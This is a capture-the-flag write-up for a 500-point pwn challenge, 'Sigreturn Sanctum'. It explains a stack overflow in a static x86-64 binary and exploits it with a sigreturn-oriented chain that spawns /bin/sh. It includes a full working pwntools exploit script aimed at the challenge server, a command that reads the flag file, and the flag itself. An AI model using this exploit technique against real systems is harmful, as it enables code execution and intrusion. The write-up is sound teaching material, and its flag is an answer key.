===============================================================================
RUET CTF 2026 Preliminary - Sigreturn Sanctum Writeup
Category: Pwn
Points: 500
Author: DOCTOR_STRANGE
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
A 64-bit statically linked program reads 0x200 bytes into a 0x48-byte stack
area. NX is enabled, and the intended route is sigreturn-oriented programming.

FILES PROVIDED:
---------------
- sanctum             (static x86-64 ELF, non-PIE, NX enabled)
- sanctum.zip         (archive containing sanctum)

SOLUTION:
---------

1. FIND THE STACK OVERFLOW

   `main` reserves 0x48 bytes and calls `read(0, rsp, 0x200)`. The saved return
   address is therefore 72 bytes after the start of the input. Although
   `checksec` reports a canary, that is a false positive from the statically
   linked libc's `__stack_chk_fail` symbol: neither `main` nor `reflect` checks
   a stack canary.

   `reflect` at 0x401730 has the same oversized read. The first payload uses
   the main overflow to return into `reflect`, giving a second 0x200-byte read
   for the actual chain.

2. BUILD THE SROP CHAIN

   The binary is non-PIE, so the gadgets and writable `.bss` address are fixed.
   The second stage calls `__libc_read(0, 0x4a9000, 8)` to place `/bin/sh\0` in
   writable memory. It then sets `rax` to 15 (`rt_sigreturn`) and executes the
   syscall instruction at 0x401186. The sigreturn frame restores `rax=59`
   (`execve`), `rdi=0x4a9000`, `rsi=0`, `rdx=0`, and `rip=0x401186`. Executing
   that syscall starts `/bin/sh`.

3. READ THE FLAG

   The shell inherits the network connection as stdin and stdout. Sending
   `cat /home/ctf/flag.txt` through it prints the flag. The same exploit was
   validated locally against the supplied ELF and then run against the remote
   service.

EXPLOIT SCRIPT:
---------------
Run from the challenge workspace root. With no arguments it attacks the
remote service; adding `LOCAL` runs the exploit against the extracted ELF.

```python
#!/usr/bin/env python3
from pwn import *
import time
import os

context.arch = "amd64"
context.log_level = "info"

BIN = "Pwn/Sigreturn Sanctum/files/sanctum"
HOST = "chal.ctfruetcsefest2k27.site"
PORT = 31821

REFLECT = 0x401730
POP_RAX = 0x411267
POP_RDI = 0x402021
POP_RSI = 0x40665A
POP_RDX_RBX = 0x45F737
READ = 0x4111A0
SYSCALL = 0x401186
BSS = 0x4A9000


def build_stage():
    frame = SigreturnFrame()
    frame.rax = 59                 # execve
    frame.rdi = BSS                # staged "/bin/sh\0"
    frame.rsi = 0
    frame.rdx = 0
    frame.rsp = BSS + 0x100
    frame.rip = SYSCALL

    chain = flat(
        b"A" * 72,
        POP_RDI, 0,
        POP_RSI, BSS,
        POP_RDX_RBX, 8, 0,
        READ,
        POP_RAX, 15,               # rt_sigreturn
        SYSCALL,
        bytes(frame),
    )
    if len(chain) > 0x200:
        raise ValueError(f"SROP stage is too large: {len(chain)} bytes")
    return chain.ljust(0x200, b"A")


def main():
    local = args.LOCAL
    io = process(BIN) if local else remote(HOST, PORT)

    # First read returns into reflect(), which provides a second 0x200-byte read.
    io.recvuntil(b"Speak your true name")
    io.send(b"A" * 72 + p64(REFLECT))
    io.recvuntil(b"void.")

    # Overflow reflect() and enter the ROP chain. It reads the shell path,
    # then triggers rt_sigreturn using the frame embedded in this payload.
    io.send(build_stage())
    time.sleep(0.1)

    default_command = "echo LOCAL_SROP_OK; exit" if local else "cat /home/ctf/flag.txt; exit"
    command = os.environ.get("CTF_COMMAND", default_command).encode() + b"\n"
    # The first eight bytes satisfy the staged read; the shell gets the rest.
    io.send(b"/bin/sh\x00" + command)
    print(io.recvall(timeout=4).decode(errors="replace"))


if __name__ == "__main__":
    main()
```

TOOLS USED:
-----------
- `file`, `checksec`, `readelf`, and `objdump` (binary triage/disassembly)
- pwntools (`SigreturnFrame`, local process, remote connection)

FLAG: RUETCTF{sr0P_7w0_1R4m35_RetURN_y0u_tO_the_Vo1D}
===============================================================================
